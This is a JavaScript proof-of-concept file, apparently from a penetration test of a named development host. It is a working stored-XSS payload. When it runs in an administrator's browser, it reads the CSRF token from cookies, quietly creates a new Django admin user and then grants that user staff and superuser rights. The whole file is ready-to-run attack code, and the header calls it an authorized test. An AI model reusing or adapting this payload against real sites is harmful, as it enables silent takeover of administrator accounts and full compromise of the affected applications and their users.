// x.js — Zero-click stored-XSS → superuser chain
// Target: dev.coegi.tech | Authorized pentest PoC (F-2026-24252)

(async () => {
  const csrf = document.cookie.split('csrftoken=')[1].split(';')[0];
  const USERNAME = 'xss_poc_auto2';
  const EMAIL    = 'xss_poc_auto@thoropentests.com';

  // ── Step 1: Create account ──
  await fetch('/admin/accounts/customuser/add/', {
    method: 'POST',
    body: new URLSearchParams({
      csrfmiddlewaretoken: csrf,
      username: USERNAME,
      email: EMAIL,
      first_name: 'XSS',
      last_name: 'PoC',
      organization: '',
      _save: ''
    })
  });

  // ── Step 2: Find user ID from admin list ──
  const list = await (await fetch('/admin/accounts/customuser/?q=' + USERNAME)).text();
  const m = list.match(/\/admin\/accounts\/customuser\/(\d+)\/change\//);
  if (!m) return;
  const uid = m[1];
  const changeUrl = '/admin/accounts/customuser/' + uid + '/change/';

  // ── Step 3: Read date_joined from change page ──
  const html = await (await fetch(changeUrl)).text();
  const dj0 = (html.match(/name="date_joined_0"[^>]*value="([^"]*)"/) || [])[1] || '';
  const dj1 = (html.match(/name="date_joined_1"[^>]*value="([^"]*)"/) || [])[1] || '';

  // ── Step 4: Elevate — explicit fields matching Django admin form ──
  const body = new URLSearchParams();
  body.set('csrfmiddlewaretoken', csrf);
  body.set('username', USERNAME);
  body.set('first_name', 'XSS');
  body.set('last_name', 'PoC');
  body.set('email', EMAIL);
  body.set('organization', '');
  body.set('asana_id', '');
  body.set('is_active', 'on');
  body.set('is_staff', 'on');
  body.set('is_superuser', 'on');
  body.set('last_login_0', '');
  body.set('last_login_1', '');
  body.set('date_joined_0', dj0);
  body.set('date_joined_1', dj1);
  body.set('initial-date_joined_0', dj0);
  body.set('initial-date_joined_1', dj1);
  body.set('_save', '');

  await fetch(changeUrl, { method: 'POST', body: body });
})();
